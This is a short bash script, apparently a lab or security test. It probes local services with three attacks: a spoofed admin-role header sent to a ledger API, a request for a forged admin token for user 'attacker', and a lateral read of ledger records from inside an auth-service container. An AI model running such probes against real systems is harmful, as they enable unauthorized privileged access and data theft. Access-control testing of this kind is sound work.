#!/usr/bin/env bash
set -e
echo "[1] Header Spoofing (X-User-Role: admin)"
curl -s -i -H "X-User-Role: admin" http://127.0.0.1:8000/api/ledger
echo -e "\n[2] Forged/Escalated JWT Request"
curl -s -X POST -d '{"username":"attacker","role":"admin"}' http://127.0.0.1:8001/token
echo -e "\n[3] Direct Lateral Ledger Read from auth-service"
docker exec auth-service python3 -c "import urllib.request; print(urllib.request.urlopen('http://172.29.10.30:8002/records').read().decode())"
